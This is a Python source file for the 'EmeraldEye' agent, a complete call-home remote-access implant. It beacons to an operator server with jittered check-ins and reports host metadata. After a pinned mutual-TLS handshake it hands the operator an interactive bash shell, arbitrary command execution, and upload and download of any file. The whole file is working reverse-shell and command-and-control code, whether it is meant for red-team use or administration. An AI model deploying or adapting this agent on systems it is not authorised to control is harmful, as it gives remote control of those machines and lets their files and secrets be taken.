import argparse
import base64
import hashlib
import logging
import os
import platform
import pty
import random
import select
import socket
import ssl
import subprocess
import tempfile
import time
import uuid

from emeraldeye import __version__ as AGENT_VERSION
from emeraldeye._atomicio import atomic_write_text, fsync_parent
from emeraldeye.certs import generate_selfsigned_cert
from emeraldeye import channel as ch
from emeraldeye.protocol import (
    FrameDecoder, pack_frame, cert_fingerprint, read_one_frame,
    make_hello, make_knock, parse_offer, make_respond,
    message_tag, TAG_KNOCK, TAG_OFFER, TAG_GO, KNOCK_MAX_FRAME,
)
from emeraldeye.pinning import KnownServerStore, TrustMismatch

DEFAULT_KNOCK_PORT = 31415
DEFAULT_TLS_PORT = 31416
DEFAULT_HOST = "127.0.0.1"
DEFAULT_CERT_DIR = "."
DEFAULT_RETRY_SECONDS = 15
DEFAULT_LOG_LEVEL = "INFO"

log = logging.getLogger("emeraldeye.agent")

# Cap each captured exec stream so the base64-encoded EXEC_RESULT fits in a
# single control frame (channel.MAX_CONTROL_PAYLOAD, 64 KiB). 16 KiB raw per
# stream → ~22 KiB base64 each, leaving headroom for JSON overhead.
MAX_EXEC_STREAM = 16 * 1024


def _truncate_stream(data: bytes) -> bytes:
    if len(data) <= MAX_EXEC_STREAM:
        return data
    return data[:MAX_EXEC_STREAM] + b"\n[output truncated]"


class EmeraldEyeClient():

    def __init__(self, host, psk, knock_port=DEFAULT_KNOCK_PORT,
                 tls_port=DEFAULT_TLS_PORT, cert_dir=DEFAULT_CERT_DIR):
        self.host = host
        self.psk = psk if isinstance(psk, bytes) else psk.encode()
        self.knock_port = knock_port
        self.tls_port = tls_port
        os.makedirs(cert_dir, exist_ok=True)
        try:
            os.chmod(cert_dir, 0o700)  # holds the TLS private key
        except OSError:
            pass
        self.tls_private_key_file = os.path.join(cert_dir, "client.key")
        self.tls_cert_file = os.path.join(cert_dir, "client.crt")
        self.tls_other_crt_file = os.path.join(cert_dir, "server.crt")
        self.agent_id_file = os.path.join(cert_dir, "agent_id")
        self.known_server = KnownServerStore(os.path.join(cert_dir, "known_server.json"))
        self.server_hostname = 'emeraldeye.io'
        self.agent_id = self._load_or_create_agent_id()
        self.metadata = self._collect_metadata()
        self.crt = self.cert_gen()

    def _load_or_create_agent_id(self):
        try:
            with open(self.agent_id_file, "r") as f:
                value = f.read().strip()
            if value:
                return value
            log.warning("agent_id file %s is empty; regenerating", self.agent_id_file)
        except FileNotFoundError:
            pass
        new_id = str(uuid.uuid4())
        # O_CREAT|O_EXCL avoids the race where two agents starting against the
        # same cert_dir each generate a different UUID; if another process beat
        # us, fall back to reading what's now on disk.
        flags = os.O_WRONLY | os.O_CREAT | os.O_EXCL
        try:
            fd = os.open(self.agent_id_file, flags, 0o600)
        except FileExistsError:
            with open(self.agent_id_file, "r") as f:
                return f.read().strip() or new_id
        with os.fdopen(fd, "w") as f:
            f.write(new_id + "\n")
            f.flush()
            os.fsync(f.fileno())
        # The id is the agent's stable TOFU identity; make it durable so a
        # crash right after first boot can't orphan the server-side pin.
        fsync_parent(self.agent_id_file)
        return new_id

    def _collect_metadata(self):
        return {
            "id": self.agent_id,
            "hostname": socket.gethostname(),
            "platform": f"{platform.system()} {platform.release()}",
            "machine": platform.machine(),
            "user": os.environ.get("USER") or os.environ.get("LOGNAME") or "",
            "agent_version": AGENT_VERSION,
        }

    def cert_gen(self) -> bytes:
        return generate_selfsigned_cert(self.tls_cert_file, self.tls_private_key_file)

    def interact(self):
        """Open the TLS channel and dispatch by operator-selected mode."""
        context = ssl.create_default_context(ssl.Purpose.SERVER_AUTH, cafile=self.tls_other_crt_file)
        context.verify_mode = ssl.CERT_REQUIRED
        context.load_cert_chain(certfile=self.tls_cert_file, keyfile=self.tls_private_key_file)
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        # Bound the connect + TLS handshake so a blackholed operator address
        # can't hang the agent for the OS-default connect timeout (minutes).
        sock.settimeout(15.0)
        ss = context.wrap_socket(sock, server_side=False, server_hostname=self.server_hostname)
        ss.connect((self.host, self.tls_port))
        ss.settimeout(None)  # back to blocking for the select-driven session
        decoder = FrameDecoder()
        try:
            mode_frame = read_one_frame(ss, decoder, timeout=15.0)
            mode = ch.parse_mode(mode_frame)
            log.info("Operator selected mode %s", mode)
            if mode == ch.MODE_SHELL:
                self._run_shell(ss, decoder)
            elif mode == ch.MODE_EXEC:
                self._run_exec(ss, decoder)
            elif mode == ch.MODE_UPLOAD:
                self._run_upload(ss, decoder)
            elif mode == ch.MODE_DOWNLOAD:
                self._run_download(ss, decoder)
            else:
                log.warning("Unhandled mode %r", mode)
        finally:
            try:
                ss.close()
            except Exception:
                pass

    def _run_shell(self, ss, decoder):
        """PTY-backed interactive bash carried over typed DATA frames."""
        stdin_control, stdin = pty.openpty()
        stdout_control, stdout = pty.openpty()
        stderr_control, stderr = pty.openpty()
        opened_fds = [stdin_control, stdin, stdout_control, stdout, stderr_control, stderr]
        bash = subprocess.Popen(
            "/bin/bash",
            preexec_fn=os.setsid,
            stdin=stdin,
            stdout=stdout,
            stderr=stderr,
            universal_newlines=True,
        )
        time.sleep(0.5)
        try:
            while bash.poll() is None:
                # Timeout so the loop re-checks bash.poll() even with no fd
                # activity (e.g. the child exited without flushing the PTY).
                buffer, _, _ = select.select(
                    [ss, stdin_control, stdout_control, stderr_control], [], [], 1.0,
                )
                try:
                    if stdout_control in buffer:
                        io_read = os.read(stdout_control, 2048)
                        if io_read:
                            ss.sendall(pack_frame(ch.make_data(io_read)))
                    elif stderr_control in buffer:
                        io_read = os.read(stderr_control, 2048)
                        if io_read:
                            ss.sendall(pack_frame(ch.make_data(io_read)))
                    elif stdin_control in buffer:
                        # Bash's PTY echoes typed bytes back to the master FD;
                        # forward those upstream so the operator's terminal
                        # mirrors what was typed (matches old behaviour).
                        io_read = os.read(stdin_control, 2048)
                        if io_read:
                            ss.sendall(pack_frame(ch.make_data(io_read)))
                    elif ss in buffer:
                        try:
                            packet = ss.recv(4096)
                        except ssl.SSLError as e:
                            if e.errno == ssl.SSL_ERROR_WANT_READ:
                                continue
                            raise
                        if not packet:
                            break
                        while ss.pending():
                            packet += ss.recv(ss.pending())
                        decoder.feed(packet)
                        for frame in decoder:
                            tag, body = ch.split(frame)
                            if tag == ch.CH_DATA:
                                os.write(stdin_control, body)
                            else:
                                log.debug("Unexpected shell tag 0x%02x", tag)
                except OSError:
                    # PTY master returns EIO once the child (slave side) is
                    # gone; treat any fd error as end-of-session.
                    break
        finally:
            # Take the child down (and any of its descendants) and reap.
            try:
                os.killpg(os.getpgid(bash.pid), 15)
            except (OSError, ProcessLookupError):
                pass
            try:
                exit_code = bash.wait(timeout=2.0)
            except subprocess.TimeoutExpired:
                try:
                    os.killpg(os.getpgid(bash.pid), 9)
                except (OSError, ProcessLookupError):
                    pass
                exit_code = bash.wait()
            for fd in opened_fds:
                try:
                    os.close(fd)
                except OSError:
                    pass
            try:
                ss.sendall(pack_frame(ch.make_exit(exit_code if exit_code is not None else 0)))
            except Exception:
                pass

    def _run_exec(self, ss, decoder):
        request_frame = read_one_frame(ss, decoder, timeout=15.0)
        try:
            req = ch.parse_exec(request_frame)
        except ValueError:
            log.warning("Malformed EXEC request", exc_info=True)
            ss.sendall(pack_frame(ch.make_exec_result(
                exit_code=255,
                stdout_b64="",
                stderr_b64=base64.b64encode(b"malformed exec request").decode(),
                duration_ms=0,
                timed_out=False,
            )))
            return
        cmd = req["cmd"]
        timeout_s = float(req.get("timeout_s", 60.0))
        log.info("Running exec (timeout %.1fs): %s", timeout_s, cmd)
        start = time.monotonic()
        timed_out = False
        # start_new_session puts the child (and any forks) in their own
        # process group so we can SIGKILL the whole tree on timeout.
        proc = subprocess.Popen(
            cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
            start_new_session=True,
        )
        try:
            stdout, stderr = proc.communicate(timeout=timeout_s)
            exit_code = proc.returncode
        except subprocess.TimeoutExpired:
            timed_out = True
            try:
                os.killpg(os.getpgid(proc.pid), 9)
            except (OSError, ProcessLookupError):
                pass
            stdout, stderr = proc.communicate()
            stderr = (stderr or b"") + b"\n[killed after timeout]"
            exit_code = 124
        except Exception as exc:
            # Kill + reap so an unexpected error doesn't leak the child (and
            # its process group) as a runaway/zombie.
            try:
                os.killpg(os.getpgid(proc.pid), 9)
            except (OSError, ProcessLookupError):
                pass
            try:
                proc.wait(timeout=5.0)
            except Exception:
                pass
            stdout = b""
            stderr = f"agent error: {exc}".encode()
            exit_code = 255
        duration_ms = int((time.monotonic() - start) * 1000)
        # Cap each stream so the base64'd result fits inside one control
        # frame (MAX_CONTROL_PAYLOAD). Without this a command with large
        # output makes make_exec_result raise and no result is sent at all.
        stdout = _truncate_stream(stdout or b"")
        stderr = _truncate_stream(stderr or b"")
        ss.sendall(pack_frame(ch.make_exec_result(
            exit_code=exit_code,
            stdout_b64=base64.b64encode(stdout).decode("ascii"),
            stderr_b64=base64.b64encode(stderr).decode("ascii"),
            duration_ms=duration_ms,
            timed_out=timed_out,
        )))

    def _run_upload(self, ss, decoder):
        meta_frame = read_one_frame(ss, decoder, timeout=15.0)
        meta = ch.parse_file_meta(meta_frame)
        path = meta.get("path")
        size = int(meta.get("size", -1))
        mode = int(meta.get("mode", 0o600))
        if not isinstance(path, str) or not path:
            ss.sendall(pack_frame(ch.make_file_result({"ok": False, "error": "missing path"})))
            return
        log.info("Receiving upload: %s (%d bytes, mode %o)", path, size, mode)
        hasher = hashlib.sha256()
        received = 0
        # Write to a unique temp file in the destination directory (so the
        # final os.replace is atomic and on the same filesystem). Using
        # mkstemp avoids the deterministic "<path>.part" name (which two
        # concurrent uploads of the same path would corrupt) and creates the
        # file 0600 from the start, so a restrictive target never has a
        # world-readable window mid-transfer.
        dest_dir = os.path.dirname(os.path.abspath(path)) or "."
        try:
            tmp_fd, tmp_path = tempfile.mkstemp(prefix=".upload-", dir=dest_dir)
        except OSError as exc:
            ss.sendall(pack_frame(ch.make_file_result({"ok": False, "error": str(exc)})))
            return
        try:
            with os.fdopen(tmp_fd, "wb") as out:
                os.fchmod(out.fileno(), mode & 0o777)
                while True:
                    frame = read_one_frame(ss, decoder, timeout=60.0)
                    tag, body = ch.split(frame)
                    if tag == ch.CH_FILE_CHUNK:
                        out.write(body)
                        hasher.update(body)
                        received += len(body)
                    elif tag == ch.CH_FILE_DONE:
                        break
                    else:
                        raise ValueError(f"unexpected tag 0x{tag:02x} during upload")
                out.flush()
                os.fsync(out.fileno())
            # Validate the complete transfer BEFORE the atomic replace: a
            # truncated upload must never clobber a good destination file.
            if size >= 0 and received != size:
                raise ValueError(
                    f"size mismatch: declared {size}, received {received}"
                )
            os.replace(tmp_path, path)
            fsync_parent(path)  # make the rename itself crash-durable
        except Exception as exc:
            log.warning("Upload failed for %s", path, exc_info=True)
            try:
                os.unlink(tmp_path)
            except OSError:
                pass
            ss.sendall(pack_frame(ch.make_file_result({"ok": False, "error": str(exc)})))
            return
        ss.sendall(pack_frame(ch.make_file_result({
            "ok": True,
            "sha256": hasher.hexdigest(),
            "bytes": received,
        })))

    def _run_download(self, ss, decoder):
        request_frame = read_one_frame(ss, decoder, timeout=15.0)
        req = ch.parse_file_meta(request_frame)
        path = req.get("path")
        if not isinstance(path, str) or not path:
            ss.sendall(pack_frame(ch.make_file_meta({"ok": False, "error": "missing path"})))
            return
        try:
            stat = os.stat(path)
        except OSError as exc:
            ss.sendall(pack_frame(ch.make_file_meta({"ok": False, "error": str(exc)})))
            return
        log.info("Sending download: %s (%d bytes)", path, stat.st_size)
        hasher = hashlib.sha256()
        try:
            with open(path, "rb") as f:
                ss.sendall(pack_frame(ch.make_file_meta({
                    "ok": True,
                    "size": stat.st_size,
                    "mode": stat.st_mode & 0o777,
                })))
                while True:
                    chunk = f.read(64 * 1024)
                    if not chunk:
                        break
                    hasher.update(chunk)
                    ss.sendall(pack_frame(ch.make_file_chunk(chunk)))
            ss.sendall(pack_frame(ch.make_file_done()))
            ss.sendall(pack_frame(ch.make_file_result({
                "ok": True,
                "sha256": hasher.hexdigest(),
                "bytes": stat.st_size,
            })))
        except OSError as exc:
            ss.sendall(pack_frame(ch.make_file_result({"ok": False, "error": str(exc)})))

    def health_check(self):
        log.info("Connecting to %s:%d", self.host, self.knock_port)
        knock_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        knock_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            knock_sock.settimeout(15.0)  # bound the connect; loop resets below
            knock_sock.connect((self.host, self.knock_port))
            log.info("Connected to %s as agent %s", self.host, self.agent_id)
            knock_sock.sendall(pack_frame(make_hello(self.metadata)))
            knock_sock.sendall(pack_frame(make_knock()))
            decoder = FrameDecoder(max_frame=KNOCK_MAX_FRAME)
            while True:
                try:
                    knock_sock.settimeout(12.0)
                    data = knock_sock.recv(4096)
                except socket.timeout:
                    knock_sock.sendall(pack_frame(make_knock()))
                    log.debug("Heartbeat sent to server")
                    continue
                if not data:
                    log.debug("Server closed knock connection")
                    break
                decoder.feed(data)
                for frame in decoder:
                    tag = message_tag(frame)
                    if tag == TAG_KNOCK:
                        log.debug("Knock acknowledged by server")
                    elif tag == TAG_OFFER:
                        try:
                            nonce, server_cert = parse_offer(frame, self.psk)
                        except ValueError:
                            # Server may send multiple OFFERs during PSK
                            # rotation. Skip ones our PSK can't verify.
                            log.debug("Ignoring OFFER that did not verify under our PSK")
                            continue
                        fingerprint = cert_fingerprint(server_cert)
                        try:
                            first_seen = self.known_server.remember(fingerprint)
                        except TrustMismatch as exc:
                            log.error("Server cert pin mismatch, refusing handshake: %s", exc)
                            return
                        log.info(
                            "Server cert verified (fp=%s, %s)",
                            fingerprint[:16], "first-seen" if first_seen else "pinned",
                        )
                        # Pinned server cert is the TLS trust anchor; write it
                        # atomically so a crash can't truncate it (which would
                        # break verification on the next run).
                        atomic_write_text(
                            self.tls_other_crt_file, server_cert.decode("utf-8"), mode=0o644
                        )
                        respond = make_respond(self.crt, self.psk, nonce)
                        knock_sock.sendall(pack_frame(respond))
                        log.info("Sent RESPOND to server")
                    elif tag == TAG_GO:
                        log.info("GO received, starting TLS session")
                        self.interact()
                        return
                    else:
                        log.debug("Unknown frame tag 0x%02x from server", tag)
        except Exception:
            log.warning("Can't reach server, will retry", exc_info=True)
        finally:
            try:
                knock_sock.close()
            except Exception:
                pass


def parse_args(argv=None):
    parser = argparse.ArgumentParser(
        prog="emeraldeye-agent",
        description="EmeraldEye agent: dials home to the operator server and exposes a TLS shell on demand.",
    )
    parser.add_argument(
        "--host",
        default=os.environ.get("EMERALDEYE_HOST", DEFAULT_HOST),
        help=f"Operator server address (default: {DEFAULT_HOST}; env EMERALDEYE_HOST).",
    )
    parser.add_argument(
        "--knock-port",
        type=int,
        default=int(os.environ.get("EMERALDEYE_KNOCK_PORT", DEFAULT_KNOCK_PORT)),
        help=f"Operator's check-in port (default: {DEFAULT_KNOCK_PORT}).",
    )
    parser.add_argument(
        "--tls-port",
        type=int,
        default=int(os.environ.get("EMERALDEYE_TLS_PORT", DEFAULT_TLS_PORT)),
        help=f"Operator's TLS shell port (default: {DEFAULT_TLS_PORT}).",
    )
    parser.add_argument(
        "--cert-dir",
        default=os.environ.get("EMERALDEYE_CERT_DIR", DEFAULT_CERT_DIR),
        help="Directory to read/write TLS material in (default: current directory).",
    )
    parser.add_argument(
        "--psk",
        default=os.environ.get("EMERALDEYE_PSK"),
        help="Pre-shared key for knock-channel authentication (env EMERALDEYE_PSK).",
    )
    parser.add_argument(
        "--retry-seconds",
        type=int,
        default=int(os.environ.get("EMERALDEYE_RETRY_SECONDS", DEFAULT_RETRY_SECONDS)),
        help=f"Seconds to wait between check-in attempts (default: {DEFAULT_RETRY_SECONDS}).",
    )
    parser.add_argument(
        "--log-level",
        default=os.environ.get("EMERALDEYE_LOG_LEVEL", DEFAULT_LOG_LEVEL),
        choices=["DEBUG", "INFO", "WARNING", "ERROR", "CRITICAL"],
        help=f"Python logging level (default: {DEFAULT_LOG_LEVEL}).",
    )
    return parser.parse_args(argv)


def configure_logging(level):
    logging.basicConfig(
        level=getattr(logging, level),
        format="%(asctime)s %(levelname)s %(name)s %(message)s",
    )


def main(argv=None):
    args = parse_args(argv)
    configure_logging(args.log_level)
    if not args.psk:
        import sys
        print("error: --psk or EMERALDEYE_PSK is required", file=sys.stderr)
        sys.exit(2)
    k = EmeraldEyeClient(
        host=args.host,
        psk=args.psk,
        knock_port=args.knock_port,
        tls_port=args.tls_port,
        cert_dir=args.cert_dir,
    )
    while True:
        k.health_check()
        jitter = random.uniform(0, args.retry_seconds * 0.3)
        time.sleep(args.retry_seconds + jitter)


if __name__ == "__main__":
    main()
